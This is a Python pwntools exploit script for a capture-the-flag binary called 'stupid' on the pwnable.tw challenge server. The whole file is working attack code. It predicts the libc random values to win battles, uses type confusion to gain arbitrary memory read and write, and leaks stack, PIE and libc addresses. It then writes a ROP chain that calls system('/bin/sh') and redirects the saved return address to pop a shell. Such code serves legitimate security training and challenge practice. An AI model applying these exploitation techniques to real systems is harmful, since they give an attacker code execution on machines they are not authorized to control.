#!/usr/bin/env python3
"""Stupid Boss: predictable battles followed by C/Python and JS/Java confusion."""
import ctypes
import re
import struct
import time

from pwn import ELF, context, log, p64, process, remote, u64

context.log_level = 'debug'
BINARY = ELF("./stupid", checksec=False)
LIBC = ELF("./run/libc.so.6", checksec=False)
context.binary = BINARY
randlib = ctypes.CDLL("./run/libc.so.6")


def pointer_double(address):
    """Decimal token whose correctly rounded binary64 encoding is address."""
    return repr(struct.unpack("<d", p64(address))[0]).encode()


def minion_moves(number):
    randlib.srand(ctypes.c_uint(0x44444444 + 4444 * number).value)
    return [(randlib.rand() % 5 + 1) % 5 for _ in range(5)]


def parse_c_version(response):
    """Use the next language's heading, not a newline within leaked memory."""
    body = response.split(b"C standard version: ", 1)[1].replace(b"\r\n", b"\n")
    return body.split(b"\n\nLanguage: ASM", 1)[0]


class Client:
    def __init__(self, tube):
        self.p = tube
        self.minions = 0
        self.projects = set()
        self.p.recvuntil(b"Your choice: ")

    def send(self, value, prompt=b"Your choice: "):
        self.p.sendline(str(value).encode() if isinstance(value, int) else value)
        return self.p.recvuntil(prompt)

    def fight(self):
        self.p.sendline(b"2")
        intro = self.p.recvuntil(b"Please enter number 1 :")
        king = b"King of the" in intro
        if king:
            # King's srand(time(NULL)) is reset for each individual move.
            moves = None
        else:
            self.minions += 1
            moves = minion_moves(self.minions)
        for i in range(5):
            if king:
                randlib.srand(int(time.time()))
                move = (randlib.rand() % 5 + 1) % 5
            else:
                move = moves[i]
            self.p.sendline(str(move).encode())
            if i != 4:
                self.p.recvuntil(f"Please enter number {i+2} :".encode())
        result = self.p.recvuntil((b"Select language 1:", b"Your choice: "))
        if result.endswith(b"Select language 1:"):
            kind = "t" if b"trojan horse" in result else "w"
            self.projects.add(kind)
            self.create(kind)
            result += self.p.recvuntil(b"Your choice: ")
        return result

    def slot(self, choice, ratio, setting, last=False):
        self.p.recvuntil(b"Your choice: ")
        self.p.sendline(str(choice).encode())
        self.p.recvuntil(b"Ratio: ")
        self.p.sendline(str(ratio).encode())
        if choice in (1, 2) and setting is not None:
            self.p.recvuntil(b"Your choice: " if isinstance(setting, int) else b"architecture of the ASM: ")
            self.p.sendline(str(setting).encode())
        if not last:
            self.p.recvuntil(b"Select language 2:")

    def create(self, kind):
        if kind == "t":
            self.slot(2, "+", 1)
            self.slot(1, 10, "amd64", last=True)
        else:
            self.p.recvuntil(b"Your choice: ")
            self.p.sendline(b"2")
            self.p.recvuntil(b"Ratio: ")
            self.p.sendline(b"+")
            self.p.recvuntil(b"Please input the version number: ")
            self.p.sendline(b"1.0")
            self.p.recvuntil(b"Select language 2:")
            self.p.recvuntil(b"Your choice: ")
            self.p.sendline(b"1")
            self.p.recvuntil(b"Ratio: ")
            self.p.sendline(b"10")
            self.p.recvuntil(b"Please input the version number: ")
            self.p.sendline(b"1.0")

    def project(self, kind):
        self.p.sendline(b"3")
        self.p.recvuntil(b"> : ")
        self.p.sendline(kind.encode())
        self.p.recvuntil(b"Your choice: ")

    def back(self):
        self.p.sendline(b"3")
        self.p.recvuntil(b"Your choice: ")

    def show(self, kind):
        self.project(kind)
        self.p.sendline(b"1")
        details = self.p.recvuntil(b"Your choice: ")
        self.back()
        return details

    def read_at(self, address):
        self.project("t")
        self.p.sendline(b"2")
        self.p.recvuntil(b"Your choice: ")
        self.p.sendline(b"3")  # Python setter on the extant C object
        self.p.recvuntil(b"Ratio: ")
        self.p.sendline(b"10")
        self.p.recvuntil(b"Please input the version number: ")
        self.p.sendline(pointer_double(address))
        self.p.recvuntil(b"Select language 2:")
        self.p.recvuntil(b"Your choice: ")
        self.p.sendline(b"1")
        self.p.recvuntil(b"Ratio: ")
        self.p.sendline(b"10")
        self.p.recvuntil(b"architecture of the ASM: ")
        self.p.sendline(b"amd64")
        self.p.recvuntil(b"Your choice: ")
        self.p.sendline(b"1")
        response = self.p.recvuntil(b"Your choice: ")
        self.back()
        return parse_c_version(response)

    def read_pointer(self, address):
        """Recover six pointer bytes across NULs that truncate the C-string leak."""
        data = b""
        while len(data) < 6:
            data += self.read_at(address + len(data))[:6-len(data)]
            if len(data) < 6:
                data += b"\0"
        return u64(data.ljust(8, b"\0"))

    def derive_addresses(self, stack):
        saved_return = stack + 0x158
        pie_ptr = self.read_pointer(saved_return)
        pie = pie_ptr - 0x40e1
        assert pie & 0xfff == 0, f"invalid PIE pointer {pie_ptr:#x}"
        assert pie != 0, f"truncated PIE pointer {pie_ptr:#x} at {saved_return:#x}"
        libc_ptr = self.read_pointer(pie + BINARY.got["read"])
        libc = libc_ptr - LIBC.symbols["read"]
        assert libc & 0xfff == 0, f"invalid libc pointer {libc_ptr:#x}"
        return pie, libc, saved_return

    def web_change(self, first, value, raw=False, trigger=False):
        self.project("w")
        self.p.sendline(b"2")
        self.p.recvuntil(b"Your choice: ")
        self.p.sendline(str(first).encode())
        self.p.recvuntil(b"Ratio: ")
        self.p.sendline(b"10")
        if first == 2:
            self.p.recvuntil(b"Please input the version number: ")
            self.p.sendline(value)
        elif first == 3:
            self.p.recvuntil(b"supported javascript engine: ")
            if raw:
                assert len(value) <= 20
                self.p.send(value.ljust(20, b"\0"))
            else:
                self.p.send(value.ljust(20, b"\0"))
        self.p.recvuntil(b"Select language 2:")
        self.p.recvuntil(b"Your choice: ")
        self.p.sendline(b"1")
        self.p.recvuntil(b"Ratio: ")
        self.p.sendline(b"10")
        self.p.recvuntil(b"Please input the version number: ")
        self.p.sendline(b"1.0")
        self.p.recvuntil(b"Your choice: ")
        if trigger:
            self.p.sendline(b"3")
        else:
            self.back()

    def write_at(self, address, data, trigger=False):
        if not hasattr(self, "javascript_initialized"):
            self.web_change(3, b"v8")
            self.javascript_initialized = True
        self.web_change(2, pointer_double(address))
        self.web_change(3, data, raw=True, trigger=trigger)

    def exploit(self):
        for n in range(100):
            self.fight()
            if self.projects == {"t", "w"}:
                break
        else:
            raise RuntimeError("could not unlock both projects")
        stack = int(re.search(rb"Ratio: (\d+) %", self.show("t")).group(1))
        pie, libc, saved_return = self.derive_addresses(stack)
        assert self.read_pointer(saved_return) == pie + 0x40e1
        log.info("stack=%#x PIE=%#x libc=%#x return=%#x",
                 stack, pie, libc, saved_return)
        chain = pie + BINARY.bss() - BINARY.address + 0x600
        binsh = libc + next(LIBC.search(b"/bin/sh\x00"))
        rop = (p64(libc + 0x21103) + p64(libc + 0x21102)
               + p64(binsh) + p64(libc + LIBC.symbols["system"]))
        self.write_at(chain, rop[:20])
        self.write_at(chain + 16, rop[16:32])
        for offset in (0, 8, 16, 24):
            observed = self.read_pointer(chain + offset)
            expected = u64(rop[offset:offset+8])
            assert observed == expected, (
                f"ROP byte mismatch at {offset}: {observed:#x} != {expected:#x}")
        self.write_at(saved_return, p64(libc + 0x3838) + p64(chain),
                      trigger=True)


def launch():
    import sys
    if "-r" in sys.argv or "REMOTE" in sys.argv:
        return remote("chall.pwnable.tw", 10409)
    return process(["./run/ld-2.23.so", "--library-path",
                    "./run:./run/root/usr/lib/x86_64-linux-gnu:./run/root/lib/x86_64-linux-gnu",
                    "./stupid"])


if __name__ == "__main__":
    cli = Client(launch())
    cli.exploit()
    cli.p.interactive()
